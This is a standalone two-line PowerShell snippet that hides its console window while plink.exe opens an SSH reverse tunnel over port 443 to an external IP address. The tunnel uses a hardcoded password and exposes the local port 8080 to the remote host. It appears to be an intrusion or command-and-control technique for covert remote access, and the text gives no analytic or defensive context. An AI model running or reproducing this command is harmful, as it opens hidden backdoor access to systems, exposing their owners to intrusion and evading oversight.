$cmd = "cmd.exe /c C:\ProgramData\plink.exe -ssh -P 443 -pw Pass123 -batch svc@185.32.124.201 -R 10000:127.0.0.1:8080"
Start-Process -WindowStyle Hidden cmd.exe -ArgumentList "/c $cmd"
